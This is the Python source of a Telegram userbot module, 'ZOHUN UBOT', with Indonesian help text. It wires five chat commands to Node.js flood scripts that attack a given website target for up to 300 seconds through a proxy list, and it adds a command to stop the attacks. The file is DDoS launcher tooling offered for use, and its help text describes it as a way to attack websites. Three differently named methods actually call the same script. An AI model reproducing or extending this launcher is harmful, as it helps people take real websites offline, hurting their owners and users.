from hydrogram import Client, filters
from hydrogram import *
from hydrogram.types import InlineKeyboardMarkup, InlineKeyboardButton
import subprocess
from Zohun.helpers import CMD, Tools

# Inisialisasi proses berdasarkan chat_id
processes = {}
time_limit = 300  # Batas waktu maksimum (dalam detik)

__MODULES__ = "DDOS"
__HELP__ = """
<blockquote><b>Bantuan Untuk ddos</b>

- <b>Perintah</b> : <code>{0}ddosfloods</code> <b>[Target] [Time]</b>
- <b>Perintah</b> : <code>{0}ddoshttp</code> <b>[Target] [Time]</b>
- <b>Perintah</b> : <code>{0}ddostls</code> <b>[Target] [Time]</b>
- <b>Perintah</b> : <code>{0}ddosbypass</code> <b>[Target] [Time]</b>
- <b>Perintah</b> : <code>{0}ddosttr</code> <b>[Target] [Time]</b>
- <b>Penjelasan : Gunakan perintah <code>{0}ddos untuk menyerang website

Total Methods: 5
Time Limit: 300
My Owner: @RimZoHun

List Methods
-floods
-http
-tls
-bypass
-ttr</b></blockquote>

"""

@CMD.UBOT("ddosfloods")
@CMD.OWNER
async def ddos_command(client, message):
    # Ambil argumen dari pesan
    args = message.text.split(maxsplit=2)
    if len(args) < 3:
        await message.reply_text("<blockquote><b>Gunakan format: ddosfloods [target] [time]</b></blockquote>")
        return

    target = args[1]
    try:
        time = int(args[2])
    except ValueError:
        await message.reply_text("Waktu harus berupa angka!")
        return

    # Validasi waktu
    if time > time_limit or time <= 0:
        await message.reply_text(f"Waktu tidak valid atau melebihi batas {time_limit} detik.")
        return

    # Jalankan proses serangan
    process = subprocess.Popen(
        ["node", "./core/helpers/floods.js", target, str(time), "110", "15", "proXy.tXt"],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE
    )

    chat_id = message.chat.id
    if chat_id not in processes:
        processes[chat_id] = []
    processes[chat_id].append(process)

    # Kirim pesan sukses
    await message.reply_text(
        f"<blockquote><b>Attack Successfully Sent By ZOHUN UBOT🔥🔥\nTarget: {target}\nTime: {time}\nRate: 110\nThread: 15\nDDOS By ZOHUN UBOT🔥🔥</b></blockquote>",
        reply_markup=InlineKeyboardMarkup(
            [[InlineKeyboardButton("Stop", callback_data=f"stop_{chat_id}")]]
        )
    )
    
@CMD.UBOT("ddoshttp")
@CMD.OWNER
async def ddos_command(client, message):
    # Ambil argumen dari pesan
    args = message.text.split(maxsplit=2)
    if len(args) < 3:
        await message.reply_text("<blockquote><b>Gunakan format: ddoshttp [target] [time]</b></blockquote>")
        return

    target = args[1]
    try:
        time = int(args[2])
    except ValueError:
        await message.reply_text("Waktu harus berupa angka!")
        return

    # Validasi waktu
    if time > time_limit or time <= 0:
        await message.reply_text(f"Waktu tidak valid atau melebihi batas {time_limit} detik.")
        return

    # Jalankan proses serangan
    process = subprocess.Popen(
        ["node", "./core/helpers/http.js", target, str(time), "110", "15", "proXy.tXt"],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE
    )

    chat_id = message.chat.id
    if chat_id not in processes:
        processes[chat_id] = []
    processes[chat_id].append(process)

    # Kirim pesan sukses
    await message.reply_text(
        f"<blockquote><b>Attack Successfully Sent By ZOHUN UBOT🔥🔥\nTarget: {target}\nTime: {time}\nRate: 110\nThread: 15\nDDOS By ZOHUN UBOT🔥🔥</b></blockquote>",
        reply_markup=InlineKeyboardMarkup(
            [[InlineKeyboardButton("Stop", callback_data=f"stop_{chat_id}")]]
        )
    )
    
@CMD.UBOT("ddostls")
@CMD.OWNER
async def ddos_command(client, message):
    # Ambil argumen dari pesan
    args = message.text.split(maxsplit=2)
    if len(args) < 3:
        await message.reply_text("<blockquote><b>Gunakan format: ddostls [target] [time]</b></blockquote>")
        return

    target = args[1]
    try:
        time = int(args[2])
    except ValueError:
        await message.reply_text("Waktu harus berupa angka!")
        return

    # Validasi waktu
    if time > time_limit or time <= 0:
        await message.reply_text(f"Waktu tidak valid atau melebihi batas {time_limit} detik.")
        return

    # Jalankan proses serangan
    process = subprocess.Popen(
        ["node", "./core/helpers/ttr.js", target, str(time), "110", "15", "proXy.tXt"],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE
    )

    chat_id = message.chat.id
    if chat_id not in processes:
        processes[chat_id] = []
    processes[chat_id].append(process)

    # Kirim pesan sukses
    await message.reply_text(
        f"<blockquote><b>Attack Successfully Sent By ZOHUN UBOT🔥🔥\nTarget: {target}\nTime: {time}\nRate: 110\nThread: 15\nDDOS By ZOHUN UBOT🔥🔥</b></blockquote>",
        reply_markup=InlineKeyboardMarkup(
            [[InlineKeyboardButton("Stop", callback_data=f"stop_{chat_id}")]]
        )
    )

@CMD.UBOT("ddosbypass")
@CMD.OWNER
async def ddos_command(client, message):
    # Ambil argumen dari pesan
    args = message.text.split(maxsplit=2)
    if len(args) < 3:
        await message.reply_text("<blockquote><b>Gunakan format: ddosbypass [target] [time]</b></blockquote>")
        return

    target = args[1]
    try:
        time = int(args[2])
    except ValueError:
        await message.reply_text("Waktu harus berupa angka!")
        return

    # Validasi waktu
    if time > time_limit or time <= 0:
        await message.reply_text(f"Waktu tidak valid atau melebihi batas {time_limit} detik.")
        return

    # Jalankan proses serangan
    process = subprocess.Popen(
        ["node", "./core/helpers/ttr.js", target, str(time), "110", "15", "proXy.tXt"],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE
    )

    chat_id = message.chat.id
    if chat_id not in processes:
        processes[chat_id] = []
    processes[chat_id].append(process)

    # Kirim pesan sukses
    await message.reply_text(
        f"<blockquote><b>Attack Successfully Sent By ZOHUN UBOT🔥🔥\nTarget: {target}\nTime: {time}\nRate: 110\nThread: 15\nDDOS By ZOHUN UBOT🔥🔥</b></blockquote>",
        reply_markup=InlineKeyboardMarkup(
            [[InlineKeyboardButton("Stop", callback_data=f"stop_{chat_id}")]]
        )
    )

@CMD.UBOT("ddosttr")
@CMD.OWNER
async def ddos_command(client, message):
    # Ambil argumen dari pesan
    args = message.text.split(maxsplit=2)
    if len(args) < 3:
        await message.reply_text("<blockquote><b>Gunakan format: ddosttr [target] [time]</b></blockquote>")
        return

    target = args[1]
    try:
        time = int(args[2])
    except ValueError:
        await message.reply_text("Waktu harus berupa angka!")
        return

    # Validasi waktu
    if time > time_limit or time <= 0:
        await message.reply_text(f"Waktu tidak valid atau melebihi batas {time_limit} detik.")
        return

    # Jalankan proses serangan
    process = subprocess.Popen(
        ["node", "./core/helpers/ttr.js", target, str(time), "110", "15", "proXy.tXt"],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE
    )

    chat_id = message.chat.id
    if chat_id not in processes:
        processes[chat_id] = []
    processes[chat_id].append(process)

    # Kirim pesan sukses
    await message.reply_text(
        f"<blockquote><b>Attack Successfully Sent By ZOHUN UBOT🔥🔥\nTarget: {target}\nTime: {time}\nRate: 110\nThread: 15\nDDOS By ZOHUN UBOT🔥🔥</b></blockquote>",
        reply_markup=InlineKeyboardMarkup(
            [[InlineKeyboardButton("Stop", callback_data=f"stop_{chat_id}")]]
        )
    )

@CMD.UBOT("stopddos")
@CMD.OWNER
async def stop_attack(client, message):
    chat_id = message.chat.id
    if chat_id in processes and processes[chat_id]:
        for process in processes[chat_id]:
            process.terminate()
        processes[chat_id] = []
        await message.reply_text("Attack berhasil dihentikan!")
    else:
        await message.reply_text("Tidak ada proses yang berjalan untuk dihentikan.")
